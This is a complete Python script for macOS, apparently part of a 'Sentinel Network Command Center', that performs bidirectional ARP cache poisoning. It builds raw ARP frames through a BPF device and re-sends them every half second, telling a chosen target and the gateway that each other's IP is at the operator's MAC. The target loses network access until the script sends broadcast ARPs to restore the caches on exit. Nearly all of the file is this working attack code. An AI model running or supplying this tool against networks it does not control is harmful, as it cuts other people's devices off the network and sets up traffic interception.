#!/usr/bin/env python3
"""
ARP Isolation Engine for Sentinel Network Command Center.
Performs bidirectional ARP cache poisoning to block a target device's network access.

Usage: sudo python3 arp_isolate.py <interface> <gateway_ip> <gateway_mac> <target_ip> <target_mac> <our_mac>

How it works:
  1. Sends spoofed ARP replies to the TARGET telling it the GATEWAY is at OUR MAC.
     → Target sends all internet traffic to us instead of the router.
  2. Sends spoofed ARP replies to the GATEWAY telling it the TARGET is at OUR MAC.
     → Gateway sends return traffic to us instead of the target.
  3. Since IP forwarding is NOT enabled, packets are silently dropped.
     → Target is completely isolated from the network.

On termination (SIGTERM/SIGINT), sends corrective ARP replies to restore connectivity.
"""

import os
import sys
import struct
import socket
import signal
import time
import fcntl

# macOS BPF ioctl constants
BIOCSETIF = 0x8020426c
BIOCIMMEDIATE = 0x80044270
BIOCSHDRCMPLT = 0x80044275

def mac_to_bytes(mac_str):
    """Convert 'aa:bb:cc:dd:ee:ff' to 6 bytes."""
    return bytes(int(b, 16) for b in mac_str.split(':'))

def ip_to_bytes(ip_str):
    """Convert '1.2.3.4' to 4 bytes."""
    return socket.inet_aton(ip_str)

def build_arp_reply(src_mac_bytes, src_ip_bytes, dst_mac_bytes, dst_ip_bytes):
    """Construct a raw Ethernet frame containing an ARP Reply packet."""
    # Ethernet Header: dst_mac | src_mac | EtherType (0x0806 = ARP)
    eth = struct.pack('!6s6sH', dst_mac_bytes, src_mac_bytes, 0x0806)

    # ARP Packet: HW type | Proto type | HW size | Proto size | Opcode | Sender MAC | Sender IP | Target MAC | Target IP
    arp = struct.pack('!HHBBH6s4s6s4s',
        0x0001,       # Hardware type: Ethernet
        0x0800,       # Protocol type: IPv4
        6,            # Hardware address length
        4,            # Protocol address length
        0x0002,       # Opcode: ARP Reply
        src_mac_bytes,
        src_ip_bytes,
        dst_mac_bytes,
        dst_ip_bytes
    )

    return eth + arp

def open_bpf():
    """Open an available BPF device on macOS."""
    for i in range(256):
        try:
            fd = os.open(f'/dev/bpf{i}', os.O_RDWR)
            return fd
        except PermissionError:
            raise PermissionError("BPF device access requires root privileges. Run with sudo.")
        except OSError:
            continue
    raise RuntimeError("No available BPF device found.")

def bind_bpf(fd, iface):
    """Bind BPF file descriptor to a network interface."""
    # struct ifreq with 16-byte interface name
    ifreq = struct.pack('16s', iface.encode('utf-8'))
    fcntl.ioctl(fd, BIOCSETIF, ifreq)
    # Set header complete mode (we provide full Ethernet header)
    fcntl.ioctl(fd, BIOCSHDRCMPLT, struct.pack('I', 1))

def main():
    if len(sys.argv) != 7:
        print("Usage: sudo python3 arp_isolate.py <iface> <gw_ip> <gw_mac> <target_ip> <target_mac> <our_mac>")
        sys.exit(1)

    iface      = sys.argv[1]
    gw_ip      = sys.argv[2]
    gw_mac     = sys.argv[3]
    target_ip  = sys.argv[4]
    target_mac = sys.argv[5]
    our_mac    = sys.argv[6]

    target_mac_is_na = target_mac.startswith("N/A")

    our_mac_b    = mac_to_bytes(our_mac)
    gw_mac_b     = mac_to_bytes(gw_mac)
    gw_ip_b      = ip_to_bytes(gw_ip)
    target_ip_b  = ip_to_bytes(target_ip)

    if not target_mac_is_na:
        target_mac_b = mac_to_bytes(target_mac)
    else:
        target_mac_b = None

    fd = open_bpf()
    bind_bpf(fd, iface)

    # Poison packets:
    # 1. Tell target: "gateway IP is at OUR MAC" (only if target MAC is available)
    if target_mac_b:
        poison_target = build_arp_reply(our_mac_b, gw_ip_b, target_mac_b, target_ip_b)
    else:
        poison_target = None
    # 2. Tell gateway: "target IP is at OUR MAC" → gateway sends return traffic to us
    poison_gateway = build_arp_reply(our_mac_b, target_ip_b, gw_mac_b, gw_ip_b)

    # Restore packets (sent on shutdown):
    # 1. Tell target: "gateway IP is at REAL gateway MAC" → restore normal routing
    if target_mac_b:
        restore_target = build_arp_reply(gw_mac_b, gw_ip_b, target_mac_b, target_ip_b)
        restore_gateway = build_arp_reply(target_mac_b, target_ip_b, gw_mac_b, gw_ip_b)
    else:
        restore_target = None
        restore_gateway = None

    running = True

    def handle_signal(signum, frame):
        nonlocal running
        running = False

    signal.signal(signal.SIGTERM, handle_signal)
    signal.signal(signal.SIGINT, handle_signal)

    sys.stdout.write(f"[ARP-ISOLATE] ACTIVE: Blocking {target_ip} ({target_mac}) via {iface}\n")
    sys.stdout.flush()

    try:
        while running:
            if poison_target:
                os.write(fd, poison_target)
            os.write(fd, poison_gateway)
            time.sleep(0.5)  # Re-poison every 0.5s to maintain isolation
    except Exception as e:
        sys.stderr.write(f"[ARP-ISOLATE] Error: {e}\n")
    finally:
        # Aggressive ARP cache restoration on shutdown
        sys.stdout.write(f"[ARP-ISOLATE] Restoring ARP tables for {target_ip}...\n")
        sys.stdout.flush()

        BROADCAST = b'\xff\xff\xff\xff\xff\xff'
        ZERO_MAC = b'\x00\x00\x00\x00\x00\x00'

        # Build broadcast gratuitous ARP packets (these override ALL devices' caches)
        # Gratuitous ARP from gateway: "I am gateway, my MAC is gw_mac" (broadcast)
        grat_gw_eth = struct.pack('!6s6sH', BROADCAST, gw_mac_b, 0x0806)
        grat_gw_arp = struct.pack('!HHBBH6s4s6s4s',
            0x0001, 0x0800, 6, 4, 0x0002,
            gw_mac_b, gw_ip_b,
            BROADCAST, gw_ip_b)
        grat_gw = grat_gw_eth + grat_gw_arp

        if target_mac_b:
            # Gratuitous ARP from target: "I am target, my MAC is target_mac" (broadcast)
            grat_tgt_eth = struct.pack('!6s6sH', BROADCAST, target_mac_b, 0x0806)
            grat_tgt_arp = struct.pack('!HHBBH6s4s6s4s',
                0x0001, 0x0800, 6, 4, 0x0002,
                target_mac_b, target_ip_b,
                BROADCAST, target_ip_b)
            grat_tgt = grat_tgt_eth + grat_tgt_arp
        else:
            # No target MAC: Send a standard broadcast ARP request asking "Who has target_ip? Tell gateway_ip"
            # This triggers the target to respond to the gateway, repairing the gateway's table immediately.
            grat_tgt_eth = struct.pack('!6s6sH', BROADCAST, gw_mac_b, 0x0806)
            grat_tgt_arp = struct.pack('!HHBBH6s4s6s4s',
                0x0001, 0x0800, 6, 4, 0x0001,
                gw_mac_b, gw_ip_b,
                ZERO_MAC, target_ip_b)
            grat_tgt = grat_tgt_eth + grat_tgt_arp

        # Send aggressively: 30 rounds over 3 seconds
        for i in range(30):
            try:
                # Unicast corrections to specific hosts (if available)
                if restore_target:
                    os.write(fd, restore_target)
                if restore_gateway:
                    os.write(fd, restore_gateway)
                # Broadcast gratuitous ARPs / requests to flush all caches on the subnet
                os.write(fd, grat_gw)
                os.write(fd, grat_tgt)
            except:
                break
            time.sleep(0.1)

        os.close(fd)
        sys.stdout.write(f"[ARP-ISOLATE] Shutdown complete. Device {target_ip} unblocked.\n")
        sys.stdout.flush()

if __name__ == '__main__':
    main()
